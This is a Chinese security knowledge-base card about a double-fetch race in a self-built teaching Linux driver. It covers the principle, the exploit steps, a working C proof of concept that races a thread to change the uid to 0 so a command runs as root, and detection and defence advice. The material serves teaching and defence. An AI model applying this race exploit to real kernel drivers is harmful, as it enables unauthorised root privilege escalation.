---
id: binary-pwn-kernel-shell-driver-double-fetch-uid-call-usermodehelper
title: Linux 字符设备驱动 double fetch：uid 校验后二次 copy_from_user 拷贝整结构，多线程改 uid 以 root 经 call_usermodehelper 执行命令
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-shell-driver-double-fetch-uid-call-usermodehelper
tags:
- pwn
- kernel
- double-fetch
- race-condition
- ioctl
- call_usermodehelper
- linux
- privilege-escalation
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V898
  verified_at: '2026-11-17T10:24:53+08:00'
  notes: 已对照原文全文核对（文章无图，images=0）：驱动两次 raw_copy_from_user（先 uid 校验、usleep_range 放大窗口、再整结构拷贝）、real_uid=udat.uid、call_usermodehelper_setup/exec 以 /bin/sh -c 执行 cmd、pthread 竞争把 uid 改 0 的 exp（100 次循环 + 重置 1000）均与原文逐行一致。原文为教学驱动（自建 /dev/shell），文中明确编译执行并成功以 root 创建 /tmp/hacker，属已打通的利用链而非理论链。与既有用户指针多次解引用 double fetch 卡（baby kernel 读 flag）为不同形态，dedup 判 related/new。未设置 affected_versions（非产品）。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-shell-driver-double-fetch-uid-call-usermodehelper/
draft: false
kb_aliases:
- /dev/shell double fetch
- uid 校验二次拷贝
- call_usermodehelper 提权
- kernel driver double fetch LPE
- ioctl raw_copy_from_user 两次拷贝
---

## 一句话结论

教学驱动 `/dev/shell` 的 ioctl 先从用户结构体拷贝 uid 校验「是否等于调用者 uid」，校验通过后睡眠一段时间再第二次 `raw_copy_from_user` 拷贝整个 `user_data`，并用新拷贝中的 uid 作为执行身份、cmd 作为命令经 `call_usermodehelper` 调 `/bin/sh -c`；竞争线程在两次拷贝之间把用户态结构体的 uid 改成 0，内核就会以 root 身份执行任意命令（double fetch 型 TOCTOU 提权）。

## 原理

- **设备与 ioctl 接口**：驱动注册字符设备 `/dev/shell`，`file_operations` 提供 `open`/`release`/`unlocked_ioctl`；用户态以 `ioctl(fd, cmd, arg)` 调用，`arg` 指向结构体 `typedef struct user_data { int uid; char cmd[100]; }`。
- **第一次取值用于校验**：`raw_copy_from_user(&udat.uid, (void *)arg, sizeof(udat.uid))` 只拷贝 uid 字段，然后判断 `udat.uid == current_uid().val`——只有「以自己的 uid 调用」才继续。
- **窗口被放大**：校验通过后驱动执行 `usleep_range(1000000, 1000001)`（教学示例故意拉长窗口；真实驱动窗口可能极短，需要 userfaultfd/FUSE 等阻塞手段放大）。
- **第二次取值用于执行**：`memset(&udat, 0, ...)` 后 `raw_copy_from_user(&udat, (void *)arg, sizeof(udat))` 再次从**用户态同一地址**拷贝整个结构体，`real_uid = udat.uid`；随后组装 `argv = {"/bin/sh", "-c", udat.cmd, NULL}`，通过 `call_usermodehelper_setup(argv[0], argv, envp, GFP_KERNEL, init_func, free_argv, NULL)` + `call_usermodehelper_exec(sub_info, UMH_WAIT_PROC)` 执行命令。
- **竞争**：校验使用第一份快照（合法 uid），执行使用第二份快照（可已被另一线程改成 0）。攻击者在另一个 pthread 中循环 `udat->uid = 0`，主线程循环调用 ioctl 并在每次调用前把 `udat.uid` 重置为合法 uid；只要某一轮第二次拷贝落在竞争线程把 uid 写成 0 的瞬间，`real_uid=0`，命令以 root 身份执行（原文用 `echo 'foo' > /tmp/hacker` 以 root 创建文件验证）。
- **本质**：校验的数据与使用的数据不是同一份快照——两次 `copy_from_user` 之间存在 TOCTOU；正确实现应一次拷贝后在副本上校验并使用。
- **与用户指针多次解引用的区别**：本形态是「两次数据拷贝」，竞态发生在两个内核副本之间，不依赖内核继续解引用用户指针；检测/防御思路相同（先拷贝、后校验、只用副本）。

## 触发条件

- 内核驱动/模块对同一用户态缓冲区做两次 `copy_from_user`，第一次用于安全检查、第二次用于特权操作参数。
- 用户态缓冲区可写，攻击者能控制两次拷贝之间的内容（pthread 紧循环即可）。
- 两次拷贝之间存在时间窗口（教学驱动用 `usleep_range` 放大；真实漏洞需视实现放大）。
- 攻击者能打开对应设备节点（示例中 `chmod 777 /dev/shell`，真实驱动权限可能更严）。
- 驱动后续以拷贝到的参数执行特权动作（本例 `call_usermodehelper` 以 uid 身份运行命令）。

## 利用步骤

1. 编译并加载教学驱动（自建内核/虚拟机环境）：`make` 生成 `shell.ko`，`insmod shell.ko`，`chmod 777 /dev/shell`（仅限授权环境）。
2. 写客户端：定义 `user_data { int uid; char cmd[100]; }`，`open("/dev/shell", O_RDWR)`。
3. 创建竞争线程：`while (!finish) udat->uid = 0;`，循环写入 0。
4. 主线程循环（原文 100 次，可调整）：每次把 `udat.uid` 重置为合法 uid（如 1000），`ioctl(fd, 0, &udat)`。
5. 竞争命中时驱动以 `real_uid=0` 执行 `cmd`，检查 `/tmp/hacker` 等标志文件属主是否为 root。
6. 命中率低时增加尝试次数/线程数量。

## PoC

客户端核心（按原文结构精简）：

```c
#include <pthread.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>

typedef struct user_data { int uid; char cmd[100]; } user_data;
int finish = 0;

void change_uid_root(void *struct_ptr) {
    user_data *udat = struct_ptr;
    while (finish == 0)
        udat->uid = 0;              // 竞争线程不断把 uid 改成 0
}

int main(void) {
    pthread_t thread;
    user_data udat;
    udat.uid = 1000;                // 合法 uid
    strcpy(udat.cmd, "echo 'foo' > /tmp/hacker");

    pthread_create(&thread, NULL, change_uid_root, &udat);

    int fd = open("/dev/shell", O_RDWR);
    for (int i = 0; i < 100; i++) { // 尝试次数可调
        ioctl(fd, 0, &udat);
        udat.uid = 1000;            // 重置为合法 uid 再试
    }
    finish = 1;
    pthread_join(thread, NULL);
    close(fd);
    return 0;
}
```

验证：`ls -l /tmp/hacker` 属主为 root 即提权成功。

## 变体与关联

- 同类型另一形态（用户指针多次解引用、CTF 读 flag）：[[binary-pwn-kernel-double-fetch-user-pointer-race-flag]]；本卡是「两次 copy_from_user 拷贝结构体 + uid 作为执行身份」的变体，后果是 root 命令执行。
- 窗口放大手段：userfaultfd、FUSE 回调阻塞、`usleep`/调试断点、大块 `copy_from_user`、并发调度压力，见 [[binary-pwn-kernel-fuse-callback-race-stabilization]] 与 [[binary-pwn-tcp-send-buffer-block-toctou-race-window]]。
- 被竞争字段可换成长度、权限标志、路径指针等；判定标准始终是「校验与使用是否同一快照」。
- `call_usermodehelper` 以指定 uid 执行命令是 rootkit/内核提权中常见的用户态落地手法。

## 检测与防御

- 防御：驱动在入口一次性 `copy_from_user`（或 `memdup_user`）到内核副本，校验与使用都只访问副本；不要在校验后再次从未验证的用户地址取值；对必须多次读取的字段使用锁/序列号。
- 设备权限最小化，生产内核不加载来源不明的模块；启用内核模块签名。
- 检测：审计驱动中同一用户指针变量出现两次以上 `copy_from_user` 的模式；监控同一 ioctl 的高频并发调用；关注异常 `call_usermodehelper` 调用与 root 属主的新文件。
- 边界：本卡为教学挑战驱动（自建模块、根权限加载），实战需对应真实驱动的类似缺陷与窗口放大能力。
